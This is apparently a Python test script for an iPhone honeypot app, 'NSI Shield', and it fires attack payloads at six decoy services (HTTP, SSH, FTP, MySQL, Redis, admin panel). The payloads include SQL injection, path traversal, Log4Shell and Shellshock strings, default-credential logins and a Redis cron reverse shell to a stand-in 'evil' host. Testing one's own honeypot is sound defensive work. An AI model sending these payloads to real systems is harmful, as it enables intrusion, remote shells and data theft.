#!/usr/bin/env python3
"""
NSI Shield — Multi-Service Attack Test
Hits all 6 honeypot services on the iPhone with service-appropriate payloads.
Run with: python3 -m shield.attack_all_services <target_ip>
"""
import socket, sys, time, threading, random

TARGET = sys.argv[1] if len(sys.argv) > 1 else "192.168.1.171"

SERVICES = [
    # (port, name, payloads)
    (8080, "HTTP Admin", [
        b"GET /admin/../../etc/passwd HTTP/1.1\r\nHost: target\r\n\r\n",
        b"POST /login HTTP/1.1\r\nHost: target\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 40\r\n\r\nuser=admin'+OR+1=1--&pass=x",
        b"GET /?q={{7*7}} HTTP/1.1\r\nHost: target\r\n\r\n",
        b"GET /api/users/1/profile.css HTTP/1.1\r\nHost: target\r\n\r\n",
        b"GET /.env HTTP/1.1\r\nHost: target\r\n\r\n",
        b"POST / HTTP/1.1\r\nHost: target\r\nContent-Length: 50\r\n\r\n${jndi:ldap://evil.com/x}",
        b"GET /wp-admin/ HTTP/1.1\r\nHost: target\r\n\r\n",
        b"GET /?id=1+UNION+SELECT+1,2,3-- HTTP/1.1\r\nHost: target\r\n\r\n",
        b"POST / HTTP/1.1\r\nHost: target\r\nContent-Length: 30\r\n\r\n() { :;}; /bin/bash -c id",
        b"GET /?q=<script>alert(1)</script> HTTP/1.1\r\nHost: target\r\n\r\n",
    ]),
    (2222, "SSH", [
        b"SSH-2.0-libssh_0.9.3\r\n",                    # SSH client hello
        b"SSH-2.0-OpenSSH_7.4p1 Ubuntu\r\n",
        b"\x00\x00\x01\x00\x05\x14" + b"\x00" * 250,   # SSH key exchange
        b"SSH-2.0-PuTTY_0.74\r\n",
        b"SSH-1.5-1.2.27\r\n",                          # Old SSH1 probe
    ]),
    (2121, "FTP", [
        b"USER anonymous\r\n",
        b"USER admin\r\n",
        b"USER root\r\n",
        b"USER administrator\r\n",
        b"PASS password\r\n",
        b"PASS 123456\r\n",
        b"SYST\r\n",
        b"LIST\r\n",
    ]),
    (3306, "MySQL", [
        b"\x1a\x00\x00\x01\x85\xa6\x03\x00\x00\x00\x00\x01\x08\x00\x00\x00"  # MySQL handshake
        b"\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"
        b"\x72\x6f\x6f\x74\x00",                                                # 'root' login attempt
        b"\x00" * 4 + b"\x03SELECT user()",          # MySQL COM_QUERY
        b"\x00" * 4 + b"\x03SHOW DATABASES",
        b"\x00" * 4 + b"\x03SELECT * FROM users",
    ]),
    (6379, "Redis", [
        b"PING\r\n",
        b"INFO\r\n",
        b"CONFIG GET *\r\n",
        b"KEYS *\r\n",
        b"SET shell \"\\n\\n\\n*/1 * * * * /bin/bash -i >& /dev/tcp/evil/443 0>&1\\n\\n\\n\\n\"\r\n",
        b"CONFIG SET dir /var/spool/cron\r\n",
        b"CONFIG SET dbfilename root\r\n",
        b"SAVE\r\n",
        b"SLAVEOF evil.com 6379\r\n",
    ]),
    (9090, "Admin Panel", [
        b"GET / HTTP/1.1\r\nHost: target\r\nAuthorization: Basic YWRtaW46YWRtaW4=\r\n\r\n",  # admin:admin
        b"GET /api/v1/secrets HTTP/1.1\r\nHost: target\r\n\r\n",
        b"GET /actuator/env HTTP/1.1\r\nHost: target\r\n\r\n",
        b"POST /api/exec HTTP/1.1\r\nHost: target\r\nContent-Length: 20\r\n\r\ncmd=cat+/etc/passwd",
        b"GET /metrics HTTP/1.1\r\nHost: target\r\n\r\n",
        b"GET /swagger.json HTTP/1.1\r\nHost: target\r\n\r\n",
    ]),
]

total_hits = 0
total_errors = 0
lock = threading.Lock()

def attack_service(port, name, payloads, rounds=3):
    global total_hits, total_errors
    for r in range(rounds):
        for payload in payloads:
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(3)
                s.connect((TARGET, port))
                # Receive banner
                try:
                    banner = s.recv(1024)
                    if banner:
                        pass  # Got banner — honeypot engaged
                except:
                    pass
                # Send attack payload
                s.send(payload)
                # Small receive attempt
                try:
                    s.recv(256)
                except:
                    pass
                s.close()
                with lock:
                    total_hits += 1
                print(f"  [{name}:{port}] HIT  {payload[:40].decode('utf-8', errors='replace')!r}")
            except Exception as e:
                with lock:
                    total_errors += 1
                print(f"  [{name}:{port}] MISS {e}")
            time.sleep(0.05)

print(f"NSI Shield — Multi-Service Attack against {TARGET}")
print(f"Services: {', '.join(f'{name}:{port}' for port, name, _ in SERVICES)}")
print("=" * 70)

threads = []
for port, name, payloads in SERVICES:
    t = threading.Thread(target=attack_service, args=(port, name, payloads), daemon=True)
    threads.append(t)

# Fire all services simultaneously
for t in threads:
    t.start()

for t in threads:
    t.join(timeout=60)

print()
print("=" * 70)
total_attacks = sum(len(p) * 3 for _, _, p in SERVICES)
print(f"Attacks fired  : {total_hits + total_errors}/{total_attacks}")
print(f"Connections hit: {total_hits}")
print(f"Failed (closed): {total_errors}")
print()
print("Check NSIShield on your iPhone — each hit fires a notification.")
